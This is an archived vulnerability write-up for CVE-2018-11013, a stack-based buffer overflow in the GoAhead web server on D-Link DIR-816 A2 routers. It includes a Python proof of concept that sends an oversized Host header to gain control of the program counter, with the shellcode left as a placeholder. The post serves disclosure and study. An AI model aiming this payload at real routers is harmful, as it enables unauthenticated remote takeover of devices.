---
title: D-Link DIR-816 A2 (CN) router stack-based buffer overflow
author: '0x3f97'
blog_name: '0x3f97'
blog_url: https://0x3f97.github.io/
source_url: https://0x3f97.github.io/exploit/2018/05/13/D-Link-DIR-816-A2-CN-router-stack-based-buffer-overflow
published_at: '2018-05-13'
archived_at: '2027-01-01'
category: 04-vuln-research
tags:
- router-exploitation
summary: This is the detail about CVE-2018-11013.
license: 版权归原作者所有
content_hash: sha256:e58a24a302036be2f397d449dd02b5f568db9d88227d8882a95a96758f3daf54
---

> **原文标题**：D-Link DIR-816 A2 (CN) router stack-based buffer overflow
> **作者 / 博客**：0x3f97（[0x3f97](https://0x3f97.github.io/)）
> **原文链接**：<https://0x3f97.github.io/exploit/2018/05/13/D-Link-DIR-816-A2-CN-router-stack-based-buffer-overflow>
> **发布日期**：2018-05-13 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

**This is the detail about CVE-2018-11013.**

# Vulnerability Description

Stack-based buffer overflow in the websRedirect function in GoAhead on D-Link DIR-816 A2 (CN) routers with
firmware version 1.10B05 allows unauthenticated remote attackers to execute arbitrary code via a request with
a long HTTP Host header.

# Vulnerability Detail

The vulnerability exists in the websRedirect function in the GoAhead web server.

After access the router’s WiFi or router’s web service is opening on the Internet, send a GET request with
long HTTP Host header to sharefile function then triggers websRedirect function, and a piece of code do copy
Host header string to stack with no length limit locate on 0x41EAE4, so we could control the $pc register.

![](./images/01.webp)

# Poc

A simple proving.

For the vendor’s security, we will not provide the full exploitation before this issue report was confirmed.

**[poc.py]:**

```
# Tested product: DIR-816 (CN)
# Hardware version: A2
# Firmware version: v1.10B05 (2018/01/04)
# Firmware name: DIR-816A2_FWv1.10CNB05_R1B011D88210.img
#

import socket

p = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
p.connect(("192.168.0.1" , 80))

shellcode = "A"*0x200   # *** Not the correct shellcode for exploit ***

rn = "\r\n"
strptr = "\x60\x70\xff\x7f"
padding = "\x00\x00\x00\x00"

payload = "GET /sharefile?test=A" + "HTTP/1.1" + rn
payload += "Host: " + "A"*0x70 + strptr*2 + "A"*0x24  + "\xb8\xfe\x48" + rn
payload += "User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:59.0) Gecko/20100101 Firefox/59.0" + rn
payload += "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" + rn
payload += "Accept-Language: en-US,en;q=0.5" + rn
payload += "Accept-Encoding: gzip, deflate" + rn
payload += "Cookie: curShow=; ac_login_info=passwork; test=A" + padding*0x200 + shellcode + padding*0x4000 + rn
payload += "Connection: close" + rn
payload += "Upgrade-Insecure-Requests: 1" + rn
payload += rn

p.send(payload)
print p.recv(4096)
```

With the full exploitation, we could get a reverse shell:

![](./images/02.webp)

![](./images/03.webp)
